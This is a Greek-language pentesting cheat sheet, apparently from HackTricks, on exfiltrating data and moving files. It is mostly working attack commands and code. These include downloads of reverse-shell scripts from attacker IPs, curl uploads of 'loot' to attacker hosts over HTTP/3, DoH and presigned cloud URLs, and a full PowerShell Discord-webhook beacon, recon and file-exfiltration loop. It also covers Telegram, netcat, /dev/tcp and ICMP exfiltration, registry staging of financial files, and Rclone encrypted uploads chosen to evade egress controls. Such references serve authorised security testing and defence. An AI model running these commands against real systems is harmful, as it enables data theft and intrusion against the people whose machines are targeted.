# <span class="translation-source-anchor" id="exfiltration"></span>Εξαγωγή δεδομένων

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Για ένα ολοκληρωμένο παράδειγμα προσωρινής αποθήκευσης δεδομένων στο `C:\Users\Public` και εξαγωγής τους με το Rclone, ώστε να μιμείται νόμιμα αντίγραφα ασφαλείας, δείτε την παρακάτω διαδικασία.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Συνήθως επιτρεπόμενοι τομείς για εξαγωγή πληροφοριών

Ελέγξτε το [https://lots-project.com/](https://lots-project.com/) για να βρείτε συνήθως επιτρεπόμενους τομείς που μπορούν να αποτελέσουν αντικείμενο κατάχρησης

## <span class="translation-source-anchor" id="copypaste-base64"></span>Αντιγραφή\&Επικόλληση Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Μεταφόρτωση αρχείων

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer που εμφανίζει GET και POST (καθώς και κεφαλίδες)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Η μονάδα Python [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**Διακομιστής HTTPS**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Αν οι έλεγχοι εξερχόμενης κίνησης έχουν ρυθμιστεί για επιθεώρηση του κλασικού **TCP/443** , αλλά είναι ελαστικοί με το **UDP/443**, η επιβολή του **HTTP/3** μπορεί να μεταφέρει τη μεταφορά σε **QUIC** αντί για TLS μέσω TCP. Το τελικό σημείο του εισβολέα χρειάζεται εγγενή υποστήριξη HTTP/3 (για παράδειγμα, έναν αντίστροφο διακομιστή μεσολάβησης ή ένα τελικό σημείο μεταφόρτωσης που ήδη διαφημίζει `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Μια ερευνητική εργασία του 2025 (QUIC-Exfil) διαπίστωσε ότι οι κρυπτογραφημένες κεφαλίδες του QUIC και οι δυναμικές αλλαγές διεύθυνσης μπορούν να δυσκολέψουν τον εντοπισμό της εξαγωγής δεδομένων σε επίπεδο τείχους προστασίας περισσότερο απ' ό,τι μέσω καναλιών TLS ή DNS, και παρουσίασε μια μέθοδο προτιμώμενης διεύθυνσης διακομιστή που συγκαλύπτει την εξαγωγή δεδομένων ως μετεγκατάσταση σύνδεσης από την πλευρά του διακομιστή.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Μεταφορτώσεις σε αποθηκευτικό χώρο αντικειμένων με προϋπογεγραμμένη διεύθυνση URL ή με ανάθεση

Όταν μπορείτε να δημιουργήσετε ή να αποκτήσετε μια βραχύβια **υπογεγραμμένη διεύθυνση URL**, το θύμα χρειάζεται μόνο ένα συνηθισμένο πρόγραμμα-πελάτη HTTPS. Έτσι αποφεύγεται η εγκατάσταση SDK για υπηρεσίες νέφους ή διαπιστευτηρίων μεγάλης διάρκειας στον υπολογιστή.<sup>[[8]](#references)</sup> Μπορεί επίσης να συγχωνευτεί με τη συνηθισμένη κίνηση αποθηκευτικού χώρου αντικειμένων.

**Linux / macOS (προϋπογεγραμμένο `PUT` AWS S3)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (προϋπογεγραμμένο `PUT` AWS S3)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**URL SAS του Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- Οι προ-υπογεγραμμένες διευθύνσεις URL / τα διακριτικά SAS συνήθως περιορίζουν τη **διαδρομή**, τη **μέθοδο HTTP** και τη **λήξη ισχύος**.<sup>[[8]](#references)[[10]](#references)</sup>
- Για το Azure Blob `Put Blob`, το `x-ms-blob-type: BlockBlob` είναι υποχρεωτικό.<sup>[[10]](#references)</sup>
- Αυτό το μοτίβο λειτουργεί καλά με τα `curl`, `Invoke-WebRequest` ή οποιοδήποτε προσαρμοσμένο implant μπορεί να εκδώσει ένα ακατέργαστο HTTPS `PUT`.

### goshs

Το [goshs](https://github.com/patrickhener/goshs) είναι μια αντικατάσταση του `python3 -m http.server` σε ένα μόνο εκτελέσιμο αρχείο.<sup>[[4]](#references)</sup>
Υποστηρίζει μεταφόρτωση, λήψη, WebDAV, SFTP, SMB, TLS, έλεγχο ταυτότητας, συνδέσμους κοινής χρήσης και δυνατότητες συνεργασίας OOB (DNS, SMTP, καταγραφή κατακερματισμών NTLM).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Webhooks (Discord/Slack/Teams) για C2 και εξαγωγή δεδομένων

Τα webhooks είναι τελικά σημεία HTTPS μόνο για εγγραφή, που δέχονται JSON και προαιρετικά τμήματα αρχείων. Συνήθως επιτρέπονται σε αξιόπιστους τομείς SaaS και δεν απαιτούν κλειδιά OAuth/API, γεγονός που τα καθιστά χρήσιμα για beaconing και εξαγωγή δεδομένων με ελάχιστες τριβές.<sup>[[5]](#references)[[6]](#references)</sup>

Βασικές ιδέες:
- Τελικό σημείο: το Discord χρησιμοποιεί https://discord.com/api/webhooks/<id>/<token>
- Κάντε POST με multipart/form-data, με ένα τμήμα με όνομα payload_json που περιέχει {"content":"..."} και προαιρετικά τμήματα αρχείων με όνομα file.
- Μοτίβο κύκλου λειτουργίας χειριστή: περιοδικό beacon -> αναγνώριση καταλόγων -> στοχευμένη εξαγωγή αρχείων -> απόρριψη δεδομένων αναγνώρισης -> αναμονή. Οι αποκρίσεις HTTP 204 NoContent/200 OK επιβεβαιώνουν την παράδοση.

PoC PowerShell (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- Παρόμοια μοτίβα ισχύουν και για άλλες πλατφόρμες συνεργασίας (Slack/Teams), με χρήση των εισερχόμενων webhook τους· προσαρμόστε ανάλογα τη διεύθυνση URL και το σχήμα JSON.
- Για DFIR σχετικά με τα τεχνουργήματα της κρυφής μνήμης Discord Desktop και την ανάκτηση webhook/API, δείτε τη σχετική σελίδα παρακάτω.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Μεταφόρτωση αρχείου μέσω του Telegram Bot API

Τα αρχεία που έχουν συγκεντρωθεί μπορούν να αρχειοθετηθούν και να σταλούν μέσω HTTPS σε μια συνομιλία Telegram με τη μέθοδο `sendDocument` του Bot API. Η αναφερόμενη περίπτωση χρησιμοποίησε αυτό το κανάλι για εξαγωγή αρχειοθετημένων δεδομένων.<sup>[[16]](#references)[[17]](#references)</sup>

Ο αποστολέας χρειάζεται ένα έγκυρο διακριτικό bot και μια συνομιλία προορισμού στην οποία το bot μπορεί να δημοσιεύει. Δώστε τη συνομιλία ως `chat_id` και το τοπικό αρχείο αρχειοθήκης ως πεδίο `document` του multipart/form-data. Το φιλοξενούμενο API περιορίζει επί του παρόντος τα έγγραφα στα 50 MB· ελέγξτε το πεδίο JSON `ok` για να διακρίνετε την επιτυχία από ένα σφάλμα API.<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Τεχνουργήματα μητρώου ως κανάλι επιστροφής

Όταν κώδικας εκτελείται ήδη σε έναν worker δόμησης ή τεκμηρίωσης και μπορεί να πραγματοποιήσει έλεγχο ταυτότητας σε ένα μητρώο πακέτων, το ίδιο το μητρώο μπορεί να λειτουργήσει ως κανάλι επιστροφής. Στα παραδείγματα GemStuffer, ένα payload δημιούργησε ένα **νέο gem** με αρχεία απόκρισης που είχαν ληφθεί και επιχείρησε να το προωθήσει μέσω του `/api/v1/gems` του RubyGems· ένα άλλο έγραψε την απόκριση που είχε ληφθεί στο `README.md`, αφαίρεσε το πρόγραμμα φόρτωσης `.yardopts`, και επιχείρησε να δημοσιεύσει μια **νέα έκδοση του ίδιου gem**. Αυτό διαφέρει από ένα hook κατά την εγκατάσταση και απαιτεί έγκυρα διαπιστευτήρια δημοσίευσης και πρόσβαση σε εξερχόμενο μητρώο.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Μια δεύτερη παραλλαγή χρησιμοποιούσε τη **διαμόρφωση webhook του μητρώου ως αποθηκευτικό χώρο**, όχι ως εξερχόμενη κλήση επανάκλησης. Συμπίεζε μια απόκριση με zlib, την κωδικοποιούσε σε Base64 ασφαλές για URL, αφαιρούσε το padding και τη διαχώριζε σε αριθμημένα τμήματα URL μήκους έως 220 χαρακτήρων. Με ένα κλειδί που έχει δικαίωμα διαχείρισης webhook, το `POST /api/v1/web_hooks` δέχεται τα `gem_name` και `url`· το `GET /api/v1/web_hooks.json` παραθέτει τα αποθηκευμένα URL για αυτόν τον λογαριασμό. Τα αριθμημένα τμήματα μαζί με έναν δείκτη τέλους επιτρέπουν σε έναν εξουσιοδοτημένο αναγνώστη να ανασυνθέσει τα δεδομένα. Ο κεντρικός υπολογιστής `example.com` του παραδείγματος ήταν απλώς ένα σύμβολο κράτησης θέσης μέσα στην αποθηκευμένη τιμή, όχι ένδειξη λειτουργικού τελικού σημείου C2 ή επιτυχούς παράδοσης.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Για την αρχική [διαδρομή εκτέλεσης του YARD `.yardopts`](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), το κανάλι του μητρώου αποτελεί μόνο μια δυνατότητα μετά την εκτέλεση. Πρέπει να επιβεβαιωθεί χωριστά ένα επιτυχές `POST` ή κάποιο μεταγενέστερο αναγνώσιμο τεχνούργημα· τα παραδείγματα που παρατίθενται δείχνουν κυρίως απόπειρες δημοσίευσης και καταχώρισης.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Τιμές μητρώου των Windows για προσωρινή αποθήκευση και επιστροφή αποτελεσμάτων

Με εκτέλεση κώδικα σε έναν κεντρικό υπολογιστή Windows και δικαίωμα εγγραφής σε κλειδί HKLM, το περιεχόμενο αρχείων μπορεί να αποθηκευτεί προσωρινά σε τιμές `REG_SZ` αντί για ξεχωριστά αρχεία. Στη ροή εργασιών που αναφέρθηκε, το PowerShell επέλεγε έως 40 αρχεία βάσει επέκτασης και μεγέθους, τα κωδικοποιούσε σε Base64 και αποθήκευε τη διαδρομή κάθε αρχικού αρχείου και το κωδικοποιημένο περιεχόμενο σε αριθμημένη τιμή κάτω από το `HKLM:\SOFTWARE`. Έγραφε επίσης μια τιμή καταμέτρησης. Πρόκειται για **τοπική προσωρινή αποθήκευση**, όχι για διήθηση δεδομένων από το ίδιο το μητρώο· η αναφορά περιγράφει ξεχωριστά αντίγραφα SMB και μεταφόρτωση HTTP.<sup>[[15]](#references)</sup>

Η ίδια αναφορά περιγράφει μια διαφορετική απόπειρα με εφεδρικά διαπιστευτήρια, η οποία εκτελέστηκε μέσω DCOM/CIM και χρησιμοποίησε το Remote Registry για να επιστρέψει αποτελέσματα από το `HKLM\SOFTWARE\VC31`. Η έκβασή της ήταν άγνωστη. Το συνοπτικό παράδειγμα παρακάτω δείχνει το μοτίβο προσωρινής αποθήκευσης οικονομικών αρχείων, όχι εκείνη την προηγούμενη διαδρομή επιστροφής.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Τα ονόματα των τιμών είναι αυθαίρετα. Σε αυτό το μοτίβο, ο μετρητής αυξάνεται **πριν** από τον έλεγχο του κωδικοποιημένου μεγέθους. Το αναφερόμενο σενάριο κατέστελλε επίσης τα σφάλματα εγγραφής. Επομένως, το `FINCOUNT` καταγράφει τα αρχεία που εξετάστηκαν, όχι κατ’ ανάγκη τις τιμές που γράφτηκαν· ελέγξτε ποιες τιμές υπάρχουν στην πραγματικότητα.<sup>[[15]](#references)</sup> Για μια διαφορετική διαδρομή επιστροφής, δείτε την [ανάκτηση εξόδου WMI του Impacket](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (διήθηση σε υπηρεσίες cloud/αποθήκευση αντικειμένων)

Οι σύγχρονοι χειριστές συχνά **αποθηκεύουν προσωρινά τα δεδομένα που απέσπασαν τοπικά** και στη συνέχεια χρησιμοποιούν το [Rclone](https://rclone.org/), ώστε η μεταφορά να μοιάζει με συνηθισμένη εργασία αντιγράφου ασφαλείας ή συγχρονισμού. Ένα πρακτικό μοτίβο είναι:

1. Ένα κανονικό απομακρυσμένο αποθετήριο (`s3`, `webdav`, `drive`, `mega`, ...)
2. Ένα περιτύλιγμα `crypt`, ώστε **το περιεχόμενο και τα ονόματα αρχείων να κρυπτογραφούνται στην πλευρά του πελάτη**
3. Ένα προαιρετικό περιτύλιγμα `chunker`, αν ο πάροχος επιβάλλει όρια μεγέθους αντικειμένων ή αν θέλετε μικρότερες μονάδες μεταφόρτωσης

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- Το `crypt` μπορεί να κρυπτογραφήσει τόσο το περιεχόμενο όσο και τα ονόματα των αρχείων.<sup>[[3]](#references)</sup>
- Το `chunker` διαχωρίζει διαφανώς τα μεγάλα αρχεία και τα ανασυνθέτει κατά τη λήψη.<sup>[[11]](#references)</sup>
- Το `rclone.conf` αποθηκεύει τα μυστικά του `crypt` σε **αποκρυπτογραφημένη μόνο με απόκρυψη μορφή** , η οποία δεν παρέχει ισχυρή προστασία των δεδομένων σε κατάσταση ηρεμίας.<sup>[[3]](#references)</sup> Για βραχύβιες επιχειρήσεις, προτιμήστε ένα ειδικό προσωρινό αρχείο διαμόρφωσης και διαγράψτε το στη συνέχεια. Αν πρέπει να το διατηρήσετε για περισσότερο καιρό, προτιμήστε την κρυπτογραφημένη διαχείριση ρυθμίσεων (`RCLONE_CONFIG_PASS` / `--password-command`) αντί να αφήσετε ένα απροστάτευτο `rclone.conf` στον δίσκο.<sup>[[11]](#references)</sup>
- Αν ο στόχος συγχρονίζει ήδη με **OneDrive**, **Google Drive** ή **Dropbox**, η αντιγραφή των δεδομένων στον συγχρονισμένο κατάλογο μπορεί να αξιοποιήσει έναν ήδη εγκεκριμένο client, αντί να εγκαταστήσει ένα νέο δυαδικό αρχείο μεταφοράς.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>Διακομιστής FTP (python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>Διακομιστής FTP (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>Διακομιστής FTP (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>Πελάτης **Windows**

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali ως διακομιστής

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Ή δημιουργήστε ένα κοινόχρηστο στοιχείο SMB **με χρήση του samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
Το [goshs](https://github.com/patrickhener/goshs) είναι μια εναλλακτική λύση σε ένα μόνο δυαδικό αρχείο, η οποία παρέχει αρχεία μέσω SMB και καταγράφει κατακερματισμούς NTLM από πελάτες που συνδέονται.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

Ο εισβολέας πρέπει να έχει εκτελούμενο το SSHd.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Αν το θύμα έχει SSH, ο εισβολέας μπορεί να προσαρτήσει έναν κατάλογο από το θύμα στον υπολογιστή του.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Λήψη αρχείου από το θύμα

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Μεταφόρτωση αρχείου στο θύμα

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

ευχαριστίες στο **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS μέσω HTTPS (DoH)

Αν η κλασική κίνηση DNS μέσω UDP/53 είναι θορυβώδης ή αποκλεισμένη, αλλά η εξερχόμενη κίνηση HTTPS επιτρέπεται γενικά, το συνηθισμένο μοτίβο εξαγωγής δεδομένων μέσω ετικετών DNS μπορεί να ενσωματωθεί σε αιτήματα **DoH** προς έναν δημόσιο επιλυτή. Κρατήστε κάθε ετικέτα αρκετά κάτω από το όριο των 63 byte του DNS και χρησιμοποιήστε ένα αλφάβητο ασφαλές για DNS, όπως το Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Στον έγκυρο διακομιστή DNS για το `exf.attacker.tld`, ταξινομήστε τα ερωτήματα με βάση το αριθμητικό πρόθεμα και ανασυνθέστε τη ροή Base32. Έτσι, η μεταφορά παραμένει εντός HTTPS προς τον επιλυτή, αντί για το κλασικό DNS μέσω UDP/53.<sup>[[2]](#references)</sup>

Για εργαλεία αμφίδρομης διοχέτευσης DNS (`iodine`, `dnscat2` κ.λπ.), δείτε [τη σελίδα διοχέτευσης](tunneling-and-port-forwarding.md).

## **SMTP**

Αν μπορείτε να στείλετε δεδομένα σε διακομιστή SMTP, μπορείτε να δημιουργήσετε έναν SMTP για να λάβετε τα δεδομένα με python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

Το [goshs](https://github.com/patrickhener/goshs) μπορεί να θέσει γρήγορα σε λειτουργία έναν διακομιστή SMTP για να λαμβάνει απαντητικά email κατά τη διαρροή δεδομένων OOB.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Τα email και οι απαντήσεις που λαμβάνονται εμφανίζονται απευθείας στην έξοδο του τερματικού.
Μπορεί να συνδυαστεί με τον διακομιστή callback DNS για πλήρη κάλυψη OOB:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Από προεπιλογή στα XP και 2003 (στα υπόλοιπα πρέπει να προστεθεί ρητά κατά την εγκατάσταση)

Στο Kali, **εκκινήστε τον διακομιστή TFTP**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Διακομιστής TFTP σε python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Στο **θύμα**, συνδεθείτε στον διακομιστή Kali:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Κατεβάστε ένα αρχείο με ένα PHP one-liner:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Θύμα**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
